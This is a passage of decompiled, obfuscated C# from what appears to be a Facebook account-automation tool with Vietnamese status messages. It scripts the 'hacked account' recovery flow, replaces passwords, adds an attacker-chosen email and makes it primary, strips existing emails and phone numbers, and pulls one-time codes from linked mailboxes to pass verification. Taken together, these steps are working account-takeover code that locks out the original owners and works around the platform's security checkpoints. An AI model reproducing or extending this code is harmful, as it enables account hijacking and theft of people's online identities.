				string string_3 = GClass6.A180121F(dEA907A, "action=\"(.*?)\"");
				text = GClass6.A180121F(dEA907A, "name=\"fb_dtsg\" value=\"(.*?)\"");
				text2 = GClass6.A180121F(dEA907A, "name=\"jazoest\" value=\"(.*?)\"");
				dEA907A = gclass0_0.FD34810C(string_3, "jazoest=" + text2 + "&fb_dtsg=" + text + "&pass=" + string_2);
				if (dEA907A.Contains("facebook.com/password/reauth"))
				{
					return "wrong_pass";
				}
			}
			else
			{
				num--;
				if (num <= 0)
				{
					return "false";
				}
				gclass0_0.method_0(Class21.smethod_0());
			}
		}
		if (dEA907A.Contains("/login_alerts/add/confirm/write/"))
		{
			if (F62F1CB4 == "")
			{
				return "true";
			}
			string text = GClass6.A180121F(dEA907A, "name=\"fb_dtsg\" value=\"(.*?)\"");
			string text2 = GClass6.A180121F(dEA907A, "name=\"jazoest\" value=\"(.*?)\"");
			dEA907A = gclass0_0.FD34810C("https://m.facebook.com/login_alerts/add/confirm/write/", "jazoest=" + text2 + "&fb_dtsg=" + text + "&code=" + F62F1CB4 + "&contact_point=" + F0939F91);
			if (dEA907A.Contains("/login_alerts/settings/?source=security_settings_page"))
			{
				dEA907A = gclass0_0.FD34810C("https://m.facebook.com/a/settings/email/?paipv=0", "jazoest=" + text2 + "&fb_dtsg=" + text + "&email=" + F0939F91 + "&add_email=1&qp_id=&c=&qp_h=&source_added=m_settings&save=Add+Email");
				return "true";
			}
			if (dEA907A.Contains("/login_alerts/add/confirm/write/"))
			{
				return "wrong_otp";
			}
		}
		return "false";
	}

	private bool method_31(GClass0 CE3A2839, string string_2)
	{
		string text = CE3A2839.method_1("https://m.facebook.com/settings/email/?primary_email");
		text = GClass6.smethod_48(text);
		string text2 = GClass6.A180121F(text, string_2 + "<input type=\"radio\" name=\"email\" value=\"(\\d+)\"");
		if (text2 == "")
		{
			return false;
		}
		string text3 = GClass6.A180121F(text, "name=\"fb_dtsg\" value=\"(.*?)\"");
		string text4 = GClass6.A180121F(text, "name=\"jazoest\" value=\"(.*?)\"");
		text = CE3A2839.FD34810C("https://m.facebook.com/a/settings/email/?refid=74", "jazoest=" + text4 + "&fb_dtsg=" + text3 + "&email=" + text2 + "&change_primary=1");
		return true;
	}

	private bool E62511AA(int B7B4E53A, A00DA00E a00DA00E_0, ref string string_2, string F813192F, string string_3, string B0A2549A)
	{
		a00DA00E_0.method_48();
		a00DA00E_0.B33FF529();
		try
		{
			int num;
			do
			{
				a00DA00E_0.method_14("https://facebook.com/hacked");
				a00DA00E_0.method_40(2.0);
				num = a00DA00E_0.method_122();
			}
			while (num == 1);
			if (!new List<int> { -3, -2, -1, 2 }.Contains(num))
			{
				bool flag = false;
				int tickCount = Environment.TickCount;
				int num2 = 300;
				while (true)
				{
					string text = a00DA00E_0.D817272A(0.0, new List<string> { "[value=\"someone_accessed\"]", "[name=\"submit[Get Started]\"],[aria-label=\"Get started\"]", "[name=\"submit[Go to News Feed]\"]", "button[name=\"submit[Continue]\"],[aria-label=\"Continue\"]", "[aria-label=\"Enter new password\" i] input", "[aria-label=\"Skip\"]", "[name=\"submit[Add New Email]\"]", "[name=\"new_cp\"]", "[name=\"code\"]" });
					string text2 = text;
					string text3 = text2;
					uint num3 = Class145.AE114F16(text3);
					if (num3 > 1360473598)
					{
						if (num3 <= 2427039148u)
						{
							if (num3 != 2005644923)
							{
								if (num3 != 2427039148u || !(text3 == "button[name=\"submit[Continue]\"],[aria-label=\"Continue\"]"))
								{
									goto IL_02f8;
								}
								if (a00DA00E_0.method_28("[name=\"password_new\"]"))
								{
									a00DA00E_0.D4AB1315("[name=\"password_new\"]", B0A2549A);
									a00DA00E_0.method_40(1.0);
									A5325FBA(B7B4E53A, "cPassword", B0A2549A, "pass");
									a00DA00E_0.String_3 = B0A2549A;
									if (a00DA00E_0.method_28("[name=\"password_confirm\"]"))
									{
										a00DA00E_0.D4AB1315("[name=\"password_confirm\"]", B0A2549A);
										a00DA00E_0.method_40(1.0);
									}
									if (a00DA00E_0.method_28("[name=\"password_old\"]"))
									{
										if (flag && a00DA00E_0.method_16("return document.querySelector('[name=\"password_old\"]').value;").ToString() == "")
										{
											A5325FBA(B7B4E53A, "cPassword", string_3, "pass");
											a00DA00E_0.String_3 = string_3;
											string_2 = "Fail (Sai pass)";
											method_124(B7B4E53A, "Changed pass");
											break;
										}
										flag = true;
										a00DA00E_0.D4AB1315("[name=\"password_old\"]", string_3);
										a00DA00E_0.method_40(1.0);
									}
									a00DA00E_0.F51C9FAA(text);
								}
								else if (a00DA00E_0.method_28("[name=\"selected[]\"]"))
								{
									a00DA00E_0.method_16("document.querySelectorAll('[name=\"selected[]\"]').forEach(e => {if(e.value.includes('@') || e.value.startsWith('+')) e.click(); })");
									a00DA00E_0.method_40(1.0);
									a00DA00E_0.F51C9FAA(text);
								}
								else
								{
									if (a00DA00E_0.method_16("return document.querySelector('form[action=\"/checkpoint/flow\"]').innerText.includes('\\n1\\n')").ToString().ToLower() == "true" && a00DA00E_0.method_16("return document.querySelector('form[action=\"/checkpoint/flow\"]').innerText.includes('email')").ToString().ToLower() == "false")
									{
										string_2 = "Không có tùy chọn Add mail";
										break;
									}
									a00DA00E_0.F51C9FAA(text);
								}
							}
							else
							{
								if (!(text3 == "[value=\"someone_accessed\"]"))
								{
									goto IL_02f8;
								}
								a00DA00E_0.FB967934(text);
								a00DA00E_0.method_40(1.0);
								a00DA00E_0.F51C9FAA("[name=\"confirmed\"],[aria-label=\"Continue\"]");
							}
						}
						else
						{
							if (num3 == 2675892175u)
							{
								if (text3 == "[name=\"submit[Go to News Feed]\"]")
								{
									string_2 = "Không có tùy chọn Add mail";
									break;
								}
								goto IL_02f8;
							}
							if (num3 != 3077872650u)
							{
								if (num3 != 3959105503u || !(text3 == "[name=\"new_cp\"]"))
								{
									goto IL_02f8;
								}
								a00DA00E_0.D4AB1315(text, F813192F);
								a00DA00E_0.method_40(1.0);
								a00DA00E_0.F51C9FAA("button[name=\"submit[Add]\"]");
							}
							else
							{
								if (!(text3 == "[name=\"submit[Add New Email]\"]"))
								{
									goto IL_02f8;
								}
								a00DA00E_0.F51C9FAA(text);
							}
						}
					}
					else
					{
						if (num3 > 437511382)
						{
							if (num3 != 866624054)
							{
								if (num3 == 1360473598 && text3 == "[name=\"code\"]")
								{
									return true;
								}
							}
							else if (text3 == "[name=\"submit[Get Started]\"],[aria-label=\"Get started\"]")
							{
								a00DA00E_0.FB967934(text);
								a00DA00E_0.method_40(2.0);
								a00DA00E_0.D38FD12D("[name=\"submit[Continue]\"][disabled],[aria-label=\"Continue\"][disabled]", 60);
								goto IL_0322;
							}
							goto IL_02f8;
						}
						if (num3 != 122195741)
						{
							if (num3 != 437511382 || !(text3 == "[aria-label=\"Enter new password\" i] input"))
							{
								goto IL_02f8;
							}
							a00DA00E_0.D4AB1315(text, B0A2549A);
							a00DA00E_0.method_40(1.0);
							A5325FBA(B7B4E53A, "cPassword", B0A2549A, "pass");
							a00DA00E_0.String_3 = B0A2549A;
							a00DA00E_0.F51C9FAA("[aria-label=\"Save changes\"]");
							a00DA00E_0.method_40(2.0);
							a00DA00E_0.D38FD12D("[aria-label=\"Save changes\"][disabled]", 60);
						}
						else if (!(text3 == "[aria-label=\"Skip\"]"))
						{
							goto IL_02f8;
						}
					}
					goto IL_0322;
					IL_0322:
					if (Environment.TickCount - tickCount <= num2 * 1000)
					{
						a00DA00E_0.method_40(2.0);
						continue;
					}
					string_2 = "Fail";
					break;
					IL_02f8:
					string text4 = a00DA00E_0.method_13();
					if (text4.Contains("828281030927956") || text4.Contains("1501092823525282"))
					{
						string_2 = "Fail (Checkpoint)";
						method_124(B7B4E53A, "Checkpoint");
						break;
					}
					goto IL_0322;
				}
			}
		}
		catch (Exception)
		{
			goto IL_0566;
		}
		goto IL_056c;
		IL_0566:
		a00DA00E_0.method_49();
		goto IL_056c;
		IL_056c:
		return false;
	}

	private bool method_32(int E1214CB7, A00DA00E B1A884BE, ref string string_2, string string_3, string EEA6CEAF, string string_4)
	{
		B1A884BE.method_48();
		B1A884BE.B33FF529();
		try
		{
			int num;
			do
			{
				B1A884BE.method_14("https://facebook.com/hacked");
				B1A884BE.method_40(2.0);
				num = B1A884BE.method_122();
			}
			while (num == 1);
			if (!new List<int> { -3, -2, -1, 2 }.Contains(num))
			{
				bool flag = false;
				bool flag2 = false;
				int tickCount = Environment.TickCount;
				int num2 = 300;
				while (true)
				{
					string text = B1A884BE.D817272A(0.0, new List<string> { "[value=\"someone_accessed\"]", "[name=\"submit[Get Started]\"]", "[name=\"submit[Go to News Feed]\"]", "button[name=\"submit[Continue]\"]", "[name=\"new_cp\"]", "[name=\"code\"]" });
					switch (text)
					{
					case "[value=\"someone_accessed\"]":
						B1A884BE.FB967934(text);
						B1A884BE.method_40(1.0);
						B1A884BE.F51C9FAA("[name=\"confirmed\"],[aria-label=\"Continue\"]");
						goto IL_00b2;
					default:
					{
						string text2 = B1A884BE.method_13();
						if (text2.Contains("828281030927956") || text2.Contains("1501092823525282"))
						{
							string_2 = "Fail (Checkpoint)";
							method_124(E1214CB7, "Checkpoint");
							break;
						}
						goto IL_00b2;
					}
					case "button[name=\"submit[Continue]\"]":
						if (B1A884BE.method_28("[name=\"password_new\"]"))
						{
							B1A884BE.D4AB1315("[name=\"password_new\"]", string_4);
							B1A884BE.method_40(1.0);
							A5325FBA(E1214CB7, "cPassword", string_4, "pass");
							B1A884BE.String_3 = string_4;
							if (B1A884BE.method_28("[name=\"password_confirm\"]"))
							{
								B1A884BE.D4AB1315("[name=\"password_confirm\"]", string_4);
								B1A884BE.method_40(1.0);
							}
							if (B1A884BE.method_28("[name=\"password_old\"]"))
							{
								if (flag2 && B1A884BE.method_16("return document.querySelector('[name=\"password_old\"]').value;").ToString() == "")
								{
									A5325FBA(E1214CB7, "cPassword", EEA6CEAF, "pass");
									B1A884BE.String_3 = EEA6CEAF;
									string_2 = "Fail (Sai pass)";
									method_124(E1214CB7, "Changed pass");
									break;
								}
								flag2 = true;
								B1A884BE.D4AB1315("[name=\"password_old\"]", EEA6CEAF);
								B1A884BE.method_40(1.0);
							}
							B1A884BE.F51C9FAA(text);
						}
						else if (B1A884BE.method_28("[name=\"selected[]\"]"))
						{
							flag = true;
							B1A884BE.method_16("var email = '" + string_3 + "'; document.querySelectorAll('[name=\"selected[]\"]').forEach(e => {if((e.value.includes('@') && !e.value.includes(email)) || !isNaN(e.value)) e.click(); })");
							B1A884BE.method_40(1.0);
							B1A884BE.F51C9FAA(text);
						}
						else
						{
							if (B1A884BE.method_16("return document.querySelector('form[action=\"/checkpoint/flow\"]').innerText.includes('\\n1\\n')").ToString().ToLower() == "true" && B1A884BE.method_16("return document.querySelector('form[action=\"/checkpoint/flow\"]').innerText.includes('email')").ToString().ToLower() == "false")
							{
								string_2 = "Không có tùy chọn Xóa mail";
								break;
							}
							B1A884BE.F51C9FAA(text);
						}
						goto IL_00b2;
					case "[name=\"submit[Get Started]\"]":
						B1A884BE.FB967934(text);
						B1A884BE.method_40(2.0);
						B1A884BE.D38FD12D("[name=\"submit[Continue]\"][disabled]", 60);
						goto IL_00b2;
					case "[name=\"submit[Go to News Feed]\"]":
						{
							if (flag)
							{
								string_2 = "Success";
								return true;
							}
							string_2 = "Fail";
							break;
						}
						IL_00b2:
						if (Environment.TickCount - tickCount <= num2 * 1000)
						{
							goto IL_00c8;
						}
						string_2 = "Fail";
						break;
					}
					break;
					IL_00c8:
					B1A884BE.method_40(2.0);
				}
			}
		}
		catch (Exception)
		{
			goto IL_03dc;
		}
		goto IL_03e2;
		IL_03dc:
		B1A884BE.method_49();
		goto IL_03e2;
		IL_03e2:
		return false;
	}

	private bool method_33(int A397B09F, A00DA00E a00DA00E_0, ref string string_2, string string_3, string string_4)
	{
		a00DA00E_0.B33FF529();
		a00DA00E_0.method_48();
		try
		{
			int num;
			do
			{
				a00DA00E_0.method_14("https://facebook.com/hacked");
				a00DA00E_0.method_40(2.0);
				num = a00DA00E_0.method_122();
			}
			while (num == 1);
			if (!new List<int> { -3, -2, -1, 2 }.Contains(num))
			{
				bool flag = false;
				int tickCount = Environment.TickCount;
				int num2 = 300;
				while (true)
				{
					string text = a00DA00E_0.D817272A(0.0, new List<string> { "[value=\"someone_accessed\"]", "[name=\"submit[Get Started]\"]", "[name=\"submit[Go to News Feed]\"]", "button[name=\"submit[Continue]\"]" });
					switch (text)
					{
					case "[value=\"someone_accessed\"]":
						a00DA00E_0.FB967934(text);
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.F51C9FAA("[name=\"confirmed\"],[aria-label=\"Continue\"]");
						goto IL_00af;
					default:
					{
						string text2 = a00DA00E_0.method_13();
						if (!text2.Contains("facebook.com/secured_action/block/"))
						{
							if (text2.Contains("1501092823525282") || text2.Contains("828281030927956") || text2.Contains("465803052217681") || (text2.Contains("facebook.com/nt/screen/?params=") && text2.Contains("checkpoint")))
							{
								string_2 = "Fail (Checkpoint)";
								break;
							}
							goto IL_00af;
						}
						string_2 = "Fail (Block)";
						break;
					}
					case "button[name=\"submit[Continue]\"]":
						if (a00DA00E_0.method_28("[name=\"password_new\"]"))
						{
							a00DA00E_0.D4AB1315("[name=\"password_new\"]", string_4);
							a00DA00E_0.method_40(1.0);
							string_2 = "Success";
							if (a00DA00E_0.method_28("[name=\"password_confirm\"]"))
							{
								a00DA00E_0.D4AB1315("[name=\"password_confirm\"]", string_4);
								a00DA00E_0.method_40(1.0);
							}
							if (a00DA00E_0.method_28("[name=\"password_old\"]"))
							{
								if (flag && a00DA00E_0.method_16("return document.querySelector('[name=\"password_old\"]').value;").ToString() == "")
								{
									string_2 = "Fail (Sai pass)";
									method_124(A397B09F, "Changed pass");
									break;
								}
								flag = true;
								a00DA00E_0.D4AB1315("[name=\"password_old\"]", string_3);
								a00DA00E_0.method_40(1.0);
							}
							a00DA00E_0.F51C9FAA(text);
						}
						else
						{
							a00DA00E_0.F51C9FAA(text);
						}
						goto IL_00af;
					case "[name=\"submit[Get Started]\"]":
						a00DA00E_0.FB967934(text);
						a00DA00E_0.method_40(2.0);
						a00DA00E_0.D38FD12D("[name=\"submit[Continue]\"][disabled]", 60);
						goto IL_00af;
					case "[name=\"submit[Go to News Feed]\"]":
						break;
						IL_00af:
						if (Environment.TickCount - tickCount <= num2 * 1000)
						{
							goto IL_00c4;
						}
						string_2 = "Fail";
						break;
					}
					break;
					IL_00c4:
					a00DA00E_0.method_40(2.0);
				}
			}
		}
		catch (Exception)
		{
		}
		if (string_2 == "Success")
		{
			A5325FBA(A397B09F, "cPassword", string_4, "pass");
			a00DA00E_0.String_3 = string_4;
		}
		a00DA00E_0.method_49();
		return false;
	}

	private int method_34(ref string A28D1816, int E1968183, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string F8B12294)
	{
		string text = gclass8_0.method_1("txtNewPass");
		int num = gclass8_0.method_4("cbbTypeDoiMatKhau");
		string string_3 = method_132(E1968183, "cId");
		string text2 = method_132(E1968183, "cPassword");
		if (text2 == "")
		{
			A28D1816 = "Fail (No pass)";
		}
		else
		{
			string text3 = string_2 + GClass18.EB2AF72C("Đang") + " " + F8B12294 + ": ";
			string text4 = text.smethod_1(2);
			if (text.Trim() == "")
			{
				text4 = DateTime.Now.ToString("yyMMdd") + "changepass" + GClass6.smethod_45(3);
			}
			A28D1816 = "Fail";
			switch (num)
			{
			case 0:
			{
				method_123(E1968183, string_2 + GClass18.EB2AF72C("Đang") + " " + F8B12294 + "...");
				string string_4 = "https://m.facebook.com/nt/screen/?params={\"module\":\"password_change\",\"initial_screen_id\":\"[\\\"security_checkup_start_screen\\\",null]\",\"walkthrough_modules\":[\"password_change\",\"two_factor\",\"login_alerts\"],\"source\":\"unknown\",\"entry_point\":\"topic_selection\"}&path=security-checkup/modules/&state";
				a00DA00E_0.method_14(string_4);
				a00DA00E_0.method_40(2.0);
				int num2 = 0;
				int tickCount = Environment.TickCount;
				do
				{
					string text5 = a00DA00E_0.D817272A(0.0, new List<string> { "[name=\"password_old\"]", "[type=\"submit\"]", "[data-nt=\"FB:FDS_TETRA_BUTTON\"]", "[href=\"/\"]" });
					if (!(text5 == "[name=\"password_old\"]"))
					{
						if (text5 == "[type=\"submit\"]" || text5 == "[data-nt=\"FB:FDS_TETRA_BUTTON\"]")
						{
							if (num2 > 0)
							{
								A28D1816 = "Success";
								method_129(string_3, "pass", E1968183, "cPassword", text4);
								a00DA00E_0.String_3 = text4;
								a00DA00E_0.method_40(2.0);
								break;
							}
							a00DA00E_0.E4A9D981(text5);
						}
						else if (text5 == "[href=\"/\"]")
						{
							A28D1816 = "Fail";
							break;
						}
					}
					else
					{
						if (num2 > 0)
						{
							if (a00DA00E_0.method_16("return document.querySelector('[id*=\"old_password_error_id\"]').innerText;").ToString() != "")
							{
								A28D1816 = "Fail (Sai pass)";
								method_124(E1968183, "Changed pass");
								break;
							}
							continue;
						}
						num2++;
						a00DA00E_0.D4AB1315("[name=\"password_old\"]", text2);
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.D4AB1315("[name=\"password_new\"]", text4);
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.D4AB1315("[name=\"password_confirm\"]", text4);
						a00DA00E_0.method_40(1.0);
						for (int j = 0; j < 10; j++)
						{
							a00DA00E_0.FB967934("[type=\"submit\"]");
							if (a00DA00E_0.D38FD12D("[name=\"password_old\"]", 5))
							{
								break;
							}
						}
					}
					a00DA00E_0.method_40(1.0);
				}
				while (Environment.TickCount - tickCount < 300000);
				break;
			}
			case 1:
				method_123(E1968183, string_2 + GClass18.EB2AF72C("Đang") + " " + F8B12294 + "...");
				method_33(E1968183, a00DA00E_0, ref A28D1816, text2, text4);
				break;
			case 2:
				method_123(E1968183, string_2 + GClass18.EB2AF72C("Đang") + " " + F8B12294 + " (cha\u0323y â\u0309n)...");
				try
				{
					string text6 = "";
					string text7 = "";
					for (int k = 0; k < 4; k++)
					{
						string json = a00DA00E_0.method_128(text4, text6);
						JObject jObject = JObject.Parse(json);
						if (!Convert.ToBoolean(jObject["success"]))
						{
							string text8 = jObject["error"]!.ToString();
							if (!(text8 == "continue") && !(text8 == "block"))
							{
								if (!text8.StartsWith("otp"))
								{
									break;
								}
								string text9 = text8.Split('|')[1];
								if (a00DA00E_0.ECA5A53F.Substring(a00DA00E_0.ECA5A53F.IndexOf('@') - 1, 3) != text9.Substring(text9.IndexOf('@') - 1, 3))
								{
									A28D1816 = "Fail (" + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + ")";
									break;
								}
								method_123(E1968183, text3 + "Get otp...");
								text6 = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.ECA5A53F, a00DA00E_0.String_6, a00DA00E_0.String_7, 60, "", text7);
								if (text6 == "fail")
								{
									A28D1816 = "Fail (" + GClass18.EB2AF72C("Không thể kết nối mail!") + ")";
									break;
								}
								if (text6 == "")
								{
									A28D1816 = "Fail (" + GClass18.EB2AF72C("Không lấy được otp!") + ")";
									break;
								}
								if (text6 == text7)
								{
									text6 = "";
								}
								else
								{
									text7 = text6;
								}
							}
							continue;
						}
						A28D1816 = "Success";
						method_129(string_3, "pass", E1968183, "cPassword", text4);
						a00DA00E_0.String_3 = text4;
						a00DA00E_0.method_40(2.0);
						break;
					}
				}
				catch (Exception)
				{
				}
				break;
			case 3:
			{
				method_123(E1968183, string_2 + GClass18.EB2AF72C("Đang") + " " + F8B12294 + " (cha\u0323y â\u0309n)...");
				for (int i = 0; i < 2; i++)
				{
					GClass8 gClass = ADBF772A.DB0BEA35(a00DA00E_0.D21BA33B, a00DA00E_0.String_3, a00DA00E_0.String_4, text4, a00DA00E_0.String_9, a00DA00E_0.Int32_1);
					if (!gClass.method_5("success"))
					{
						if (!(gClass.method_1("error") == "try_again"))
						{
							if (gClass.method_1("error") != "")
							{
								A28D1816 = "Fail (" + gClass.method_1("error") + ")";
							}
							break;
						}
						continue;
					}
					A28D1816 = "Success";
					method_129(string_3, "pass", E1968183, "cPassword", text4);
					a00DA00E_0.String_3 = text4;
					break;
				}
				break;
			}
			}
		}
		return 1;
	}

	private int FF1DEE3C(int int_3, string E2343C3A, A00DA00E A608B48C, GClass8 A9A070AE, string string_2)
	{
		string string_3 = A9A070AE.method_1("cbbLanguage").Split('|')[0];
		method_123(int_3, E2343C3A + GClass18.EB2AF72C("Đang") + " " + string_2 + "...");
		A608B48C.B33FF529(string_3);
		return 1;
	}

	private int method_35(ref string string_2, int FF2A2E32, string string_3, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_4)
	{
		method_123(FF2A2E32, string_3 + GClass18.EB2AF72C("Đang") + " " + string_4 + "...");
		string text = string_3 + GClass18.EB2AF72C("Đang") + " " + string_4 + ": ";
		int num = gclass8_0.method_4("cbbFacebookWeb");
		int num2 = 0;
		string text2 = method_132(FF2A2E32, "cPassword");
		try
		{
			int num3;
			switch (num)
			{
			case 0:
			{
				a00DA00E_0.method_48();
				a00DA00E_0.method_14("https://www.facebook.com/update_security_info.php");
				a00DA00E_0.method_40(1.0);
				int num4 = 0;
				while (true)
				{
					string text3 = a00DA00E_0.D817272A(10.0, new List<string> { "[name=\"pass\"]", "[name=\"mirror_submit\"]" });
					if (text3 == "[name=\"pass\"]")
					{
						if (num4 <= 2 && !a00DA00E_0.method_28(".uiBoxRed"))
						{
							num4++;
							a00DA00E_0.D4AB1315("[name=\"pass\"]", text2);
							a00DA00E_0.method_40(1.0);
							a00DA00E_0.method_23("[name=\"pass\"]");
							a00DA00E_0.method_40(1.0);
							continue;
						}
						num2 = 2;
						break;
					}
					if (text3 == "[name=\"mirror_submit\"]")
					{
						int num5 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('#mirror_section_phone .uiCloseButton.uiCloseButtonSmall').length").ToString());
						for (int i = 0; i < num5; i++)
						{
							a00DA00E_0.method_19("#mirror_section_phone .uiCloseButton.uiCloseButtonSmall");
							a00DA00E_0.method_40(1.0);
							if (!a00DA00E_0.method_28("#pop_content [name=\"confirm\"]", 10.0))
							{
								continue;
							}
							a00DA00E_0.E4A9D981("#pop_content [name=\"confirm\"]");
							for (int j = 0; j < 10; j++)
							{
								if (Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('#mirror_section_phone .uiCloseButton.uiCloseButtonSmall').length").ToString()) == num5 - i - 1)
								{
									break;
								}
								a00DA00E_0.method_40(1.0);
							}
							a00DA00E_0.method_40(1.0);
						}
						a00DA00E_0.method_14("https://www.facebook.com/settings?tab=mobile");
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.method_54();
						for (int k = 0; k < 10; k++)
						{
							if (k != 0)
							{
								a00DA00E_0.F49F5326();
							}
							try
							{
								a00DA00E_0.EC2DDB08.SwitchTo().Frame(0);
							}
							catch
							{
							}
							text3 = a00DA00E_0.D817272A(5.0, new List<string> { "[style=\"padding-bottom: 1%;\"] span a", "[class*=\"fbSettingsListItemContent\"] a" });
							if (!(text3 == ""))
							{
								if (text3 == "[style=\"padding-bottom: 1%;\"] span a")
								{
									a00DA00E_0.E4A9D981(text3);
									a00DA00E_0.method_40(1.0);
									if (!a00DA00E_0.method_28(".uiInputLabel.clearfix label", 10.0))
									{
										continue;
									}
									a00DA00E_0.method_16("document.querySelector('.uiInputLabel.clearfix label').click()");
									a00DA00E_0.method_40(1.0);
									a00DA00E_0.F51C9FAA("[class*=\"layerConfirm uiOverlayButton\"]");
									a00DA00E_0.method_40(3.0);
									switch (a00DA00E_0.D817272A(10.0, new List<string> { "[name=\"ajax_password\"]", "[id*=\"fetchstream\"] a", "[class*=\"selected uiButton uiButtonSpecial\"]", "[style=\"padding-bottom: 1%;\"] span a" }))
									{
									case "[class*=\"selected uiButton uiButtonSpecial\"]":
										num2 = 1;
										break;
									case "[id*=\"fetchstream\"] a":
										a00DA00E_0.F51C9FAA("[id*=\"fetchstream\"] a");
										a00DA00E_0.method_40(1.0);
										if (a00DA00E_0.method_28("[class*=\"uiOverlayFooter\"] [type=\"submit\"]", 10.0))
										{
											a00DA00E_0.F51C9FAA("[class*=\"uiOverlayFooter\"] [type=\"submit\"]");
											a00DA00E_0.method_40(1.0);
										}
										break;
									case "[name=\"ajax_password\"]":
										a00DA00E_0.D4AB1315("[name=\"ajax_password\"]", text2);
										a00DA00E_0.method_40(1.0);
										a00DA00E_0.F51C9FAA("[class*=\"layerConfirm uiOverlayButton\"]");
										a00DA00E_0.method_40(1.0);
										if (a00DA00E_0.C892B1B0())
										{
											return 0;
										}
										break;
									}
									continue;
								}
								a00DA00E_0.E4A9D981(text3);
								a00DA00E_0.method_40(1.0);
								if (!a00DA00E_0.method_28("[role=\"dialog\"] [class*=\"layerConfirm uiOverlayButton\"]", 10.0))
								{
									continue;
								}
								a00DA00E_0.F51C9FAA("[role=\"dialog\"] [class*=\"layerConfirm uiOverlayButton\"]");
								a00DA00E_0.method_40(1.0);
								switch (a00DA00E_0.D817272A(10.0, new List<string> { "[name=\"ajax_password\"]", "[id*=\"fetchstream\"] a", "[class*=\"selected uiButton uiButtonSpecial\"]", "[style=\"padding-bottom: 1%;\"] span a" }))
								{
								case "[class*=\"selected uiButton uiButtonSpecial\"]":
									num2 = 1;
									break;
								case "[id*=\"fetchstream\"] a":
									a00DA00E_0.F51C9FAA("[id*=\"fetchstream\"] a");
									a00DA00E_0.method_40(1.0);
									if (a00DA00E_0.method_28("[class*=\"uiOverlayFooter\"] [type=\"submit\"]", 10.0))
									{
										a00DA00E_0.F51C9FAA("[class*=\"uiOverlayFooter\"] [type=\"submit\"]");
										a00DA00E_0.method_40(1.0);
									}
									break;
								case "[name=\"ajax_password\"]":
									a00DA00E_0.D4AB1315("[name=\"ajax_password\"]", text2);
									a00DA00E_0.method_40(1.0);
									a00DA00E_0.F51C9FAA("[class*=\"layerConfirm uiOverlayButton\"]");
									a00DA00E_0.method_40(1.0);
									if (a00DA00E_0.C892B1B0())
									{
										return 0;
									}
									break;
								}
								continue;
							}
							num2 = 1;
							break;
						}
					}
					a00DA00E_0.method_49();
					goto IL_094f;
				}
				goto end_IL_0088;
			}
			default:
				num3 = ((num == 4) ? 1 : 0);
				break;
			case 1:
				num3 = 1;
				break;
			}
			if (num3 == 0)
			{
				switch (num)
				{
				case 2:
				{
					List<string> list = a00DA00E_0.method_60();
					a00DA00E_0.EE800137(list);
					num2 = 1;
					break;
				}
				case 3:
					try
					{
						string text4 = "";
						string text5 = "";
						for (int l = 0; l < 4; l++)
						{
							string json = a00DA00E_0.method_129(text4);
							JObject jObject = JObject.Parse(json);
							if (Convert.ToBoolean(jObject["success"]))
							{
								a00DA00E_0.F49F5326();
								l = 0;
								continue;
							}
							string text6 = jObject["error"]!.ToString();
							if (!(text6 == "not_found_phone"))
							{
								if (text6 == "continue" || text6 == "block")
								{
									continue;
								}
								if (!text6.StartsWith("otp"))
								{
									break;
								}
								string text7 = text6.Split('|')[1];
								if (text7.Contains("@"))
								{
									if (!(a00DA00E_0.ECA5A53F.Substring(a00DA00E_0.ECA5A53F.IndexOf('@') - 1, 3) != text7.Substring(text7.IndexOf('@') - 1, 3)))
									{
										method_123(FF2A2E32, text + "Get otp...");
										text4 = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.ECA5A53F, a00DA00E_0.String_6, a00DA00E_0.String_7, 60, "", text5);
										if (!(text4 == "fail"))
										{
											if (!(text4 == ""))
											{
												if (text4 == text5)
												{
													text4 = "";
												}
												else
												{
													text5 = text4;
												}
												continue;
											}
											string_2 = "Fail (" + GClass18.EB2AF72C("Không lấy được otp!") + ")";
										}
										else
										{
											string_2 = "Fail (" + GClass18.EB2AF72C("Không thể kết nối mail!") + ")";
										}
									}
									else
									{
										string_2 = "Fail (" + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + ")";
									}
								}
								else
								{
									string_2 = "Fail (" + GClass18.EB2AF72C("Fb bắt xác minh phone") + ")";
								}
							}
							else
							{
								num2 = 1;
							}
							goto IL_0961;
						}
					}
					catch (Exception)
					{
					}
					break;
				}
				goto IL_094f;
			}
			if (text2 == "")
			{
				num2 = 4;
			}
			else
			{
				int int_ = 0;
				switch (num)
				{
				case 1:
					int_ = 2;
					break;
				case 4:
					int_ = 3;
					break;
				}
				string json2 = a00DA00E_0.method_93(text2, int_);
				JObject jObject2 = JObject.Parse(json2);
				if (!Convert.ToBoolean(jObject2["success"]))
				{
					switch (jObject2["error"]!.ToString())
					{
					case "no_alternate_contact":
						num2 = 5;
						break;
					case "checkpoint":
						num2 = 3;
						break;
					case "changed_pass":
						num2 = 2;
						break;
					}
					goto IL_094f;
				}
				num2 = 1;
			}
			end_IL_0088:;
		}
		catch
		{
			goto IL_094f;
		}
		goto IL_0961;
		IL_094f:
		if (num2 != 3 && a00DA00E_0.C892B1B0())
		{
			num2 = 3;
		}
		goto IL_0961;
		IL_0961:
		if (string_2 == "")
		{
			string_2 = "Fail";
			switch (num2)
			{
			case 1:
				if (a00DA00E_0.method_60().Count == 0)
				{
					string_2 = "Success";
					A5325FBA(FF2A2E32, "cPhone", "0", "phone");
				}
				break;
			case 2:
				string_2 += " (Sai pass)";
				method_124(FF2A2E32, "Changed pass");
				break;
			case 3:
				string_2 += " (Checkpoint)";
				method_124(FF2A2E32, "Checkpoint");
				break;
			case 4:
				string_2 += " (No pass)";
				break;
			case 5:
				string_2 += " (No email)";
				break;
			}
		}
		return num2;
	}

	private int B3979C29(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 AFA01F3D, string string_3)
	{
		method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + " " + string_3 + "...");
		method_76(a00DA00E_0);
		return 0;
	}

